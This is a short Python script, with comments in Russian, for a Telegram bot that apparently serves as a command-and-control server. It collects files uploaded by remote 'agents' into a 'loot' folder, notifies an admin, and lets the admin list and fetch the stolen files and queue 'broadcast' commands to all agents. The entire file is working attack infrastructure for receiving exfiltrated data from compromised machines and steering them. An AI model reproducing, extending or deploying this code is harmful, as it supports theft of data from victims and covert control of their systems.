import requests, time, json, os

TOKEN   = "YOUR_BOT_TOKEN"
API     = f"https://api.telegram.org/bot{TOKEN}"
ADMIN   = 123456789          # твой chat_id
LOOT    = "./loot"
os.makedirs(LOOT, exist_ok=True)

offset = None
last_update = 0

def send(chat_id, text, parse_mode=None):
    requests.post(f"{API}/sendMessage", data={
        "chat_id": chat_id, "text": text, "parse_mode": parse_mode
    })

def send_doc(chat_id, path, caption=""):
    with open(path, "rb") as f:
        requests.post(f"{API}/sendDocument",
            data={"chat_id": chat_id, "caption": caption},
            files={"document": f})

def handle_update(u):
    global last_update
    msg = u.get("message") or u.get("edited_message")
    if not msg: return
    chat_id = msg["chat"]["id"]
    text    = msg.get("text", "")

    # документ от агента
    if "document" in msg:
        doc = msg["document"]
        fname = doc["file_name"]
        fid   = doc["file_id"]
        # скачиваем
        r = requests.get(f"{API}/getFile", params={"file_id": fid}).json()
        fpath = r["result"]["file_path"]
        data  = requests.get(f"https://api.telegram.org/file/bot{TOKEN}/{fpath}").content
        save = os.path.join(LOOT, fname)
        with open(save, "wb") as f: f.write(data)
        send(ADMIN, f"[+] loot saved: {fname} ({len(data)}b)")
        return

    # команды от тебя
    if chat_id == ADMIN and text:
        parts = text.split()
        cmd = parts[0].lower()

        if cmd == "/ping":
            send(ADMIN, "pong")
        elif cmd == "/list":
            send(ADMIN, "\n".join(os.listdir(LOOT)) or "empty")
        elif cmd == "/get" and len(parts) == 2:
            p = os.path.join(LOOT, parts[1])
            if os.path.isfile(p):
                send_doc(ADMIN, p, caption=parts[1])
            else:
                send(ADMIN, "not found")
        elif cmd == "/broadcast" and len(parts) > 1:
            # шлёт команду всем агентам (см. ниже)
            payload = " ".join(parts[1:])
            send(ADMIN, f"[broadcast queued] {payload}")
        else:
            send(ADMIN, f"unknown: {text}")

def poll():
    global offset, last_update
    while True:
        try:
            params = {"timeout": 30}
            if offset: params["offset"] = offset
            r = requests.get(f"{API}/getUpdates", params=params, timeout=40).json()
            for u in r.get("result", []):
                handle_update(u)
                offset = u["update_id"] + 1
        except Exception as e:
            print("poll err:", e)
            time.sleep(3)

if __name__ == "__main__":
    poll()
